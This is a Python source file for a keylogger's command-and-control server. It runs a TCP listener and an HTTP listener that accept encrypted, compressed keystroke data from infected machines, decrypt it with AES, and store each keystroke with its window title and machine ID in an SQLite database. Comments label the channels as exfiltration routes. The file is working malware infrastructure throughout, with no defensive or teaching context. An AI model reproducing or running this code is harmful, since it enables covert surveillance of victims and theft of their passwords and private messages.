import socket
import threading
import json
import base64
import sqlite3
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad
import hashlib
import zlib
from datetime import datetime
import logging
from http.server import HTTPServer, BaseHTTPRequestHandler
import dns.resolver

class C2Listener:
    def __init__(self, host='0.0.0.0', port=4444, encryption_key='super_secret_key_change_this'):
        self.host = host
        self.port = port
        self.encryption_key = hashlib.sha256(encryption_key.encode()).digest()
        self.setup_database()
        self.setup_logging()
        
    def setup_database(self):
        """SQLite database for persistent storage"""
        self.conn = sqlite3.connect('keylogger_data.db', check_same_thread=False)
        cursor = self.conn.cursor()
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS keystrokes (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                session_id TEXT,
                machine_id TEXT,
                timestamp DATETIME,
                window TEXT,
                key_data TEXT,
                key_type TEXT,
                received_at DATETIME DEFAULT CURRENT_TIMESTAMP
            )
        ''')
        self.conn.commit()
    
    def setup_logging(self):
        """Setup professional logging"""
        logging.basicConfig(
            level=logging.INFO,
            format='%(asctime)s - %(levelname)s - %(message)s',
            handlers=[
                logging.FileHandler('c2_server.log'),
                logging.StreamHandler()
            ]
        )
        self.logger = logging.getLogger(__name__)
    
    def decrypt_data(self, encrypted_data):
        """Decrypt client data"""
        try:
            raw_data = base64.b64decode(encrypted_data)
            iv, encrypted = raw_data[:16], raw_data[16:]
            
            cipher = AES.new(self.encryption_key, AES.MODE_CBC, iv)
            decrypted = unpad(cipher.decrypt(encrypted), AES.block_size)
            
            # Decompress
            decompressed = zlib.decompress(decrypted)
            return json.loads(decompressed.decode('utf-8'))
        except Exception as e:
            self.logger.error(f"Decryption error: {e}")
            return None
    
    def store_keystrokes(self, data):
        """Store keystrokes in database"""
        cursor = self.conn.cursor()
        
        for item in data.get('data', []):
            if item.get('type') == 'keystroke':
                cursor.execute('''
                    INSERT INTO keystrokes 
                    (session_id, machine_id, timestamp, window, key_data, key_type)
                    VALUES (?, ?, ?, ?, ?, ?)
                ''', (
                    data.get('session_id'),
                    data.get('machine_id'),
                    item.get('timestamp'),
                    item.get('window'),
                    item.get('key'),
                    'keystroke'
                ))
        
        self.conn.commit()
        self.logger.info(f"Stored {len(data.get('data', []))} items from {data.get('machine_id')}")
    
    def analyze_keystrokes(self, session_id):
        """Basic analysis of captured data"""
        cursor = self.conn.cursor()
        cursor.execute('''
            SELECT window, key_data, timestamp FROM keystrokes 
            WHERE session_id = ? ORDER BY timestamp
        ''', (session_id,))
        
        results = cursor.fetchall()
        # Implement pattern analysis here
        return f"Analyzed {len(results)} keystrokes"
    
    def handle_client(self, client_socket, address):
        """Handle incoming client connections"""
        try:
            data = client_socket.recv(65536).decode('utf-8')
            if data:
                decrypted_data = self.decrypt_data(data)
                
                if decrypted_data:
                    self.store_keystrokes(decrypted_data)
                    
                    # Analyze the data
                    analysis = self.analyze_keystrokes(decrypted_data.get('session_id'))
                    
                    # Send success response
                    response = f"SUCCESS: {analysis}"
                    client_socket.send(response.encode('utf-8'))
                    
                    self.logger.info(f"Processed data from {address[0]}")
                else:
                    client_socket.send("ERROR: Decryption failed".encode('utf-8'))
                    
        except Exception as e:
            self.logger.error(f"Client handling error: {e}")
        finally:
            client_socket.close()
    
    def start_tcp_listener(self):
        """Start TCP listener"""
        server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server.bind((self.host, self.port))
        server.listen(5)
        
        self.logger.info(f"C2 Server listening on {self.host}:{self.port}")
        
        try:
            while True:
                client_socket, address = server.accept()
                client_thread = threading.Thread(
                    target=self.handle_client,
                    args=(client_socket, address)
                )
                client_thread.daemon = True
                client_thread.start()
                
        except KeyboardInterrupt:
            self.logger.info("Server shutting down...")
        finally:
            server.close()
            self.conn.close()

# Enhanced HTTP handler for alternative exfiltration
class C2HTTPHandler(BaseHTTPRequestHandler):
    def do_POST(self):
        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length)
        
        # Process encrypted data (similar to TCP handler)
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"SUCCESS")
    
    def log_message(self, format, *args):
        # Disable default logging
        pass

def start_http_listener(port=8080):
    """Start HTTP listener for alternative exfiltration"""
    server = HTTPServer(('0.0.0.0', port), C2HTTPHandler)
    threading.Thread(target=server.serve_forever, daemon=True).start()

if __name__ == "__main__":
    # Start multiple listeners
    c2 = C2Listener(port=4444)
    
    # Start HTTP listener
    start_http_listener(8080)
    
    # Start main TCP listener
    c2.start_tcp_listener()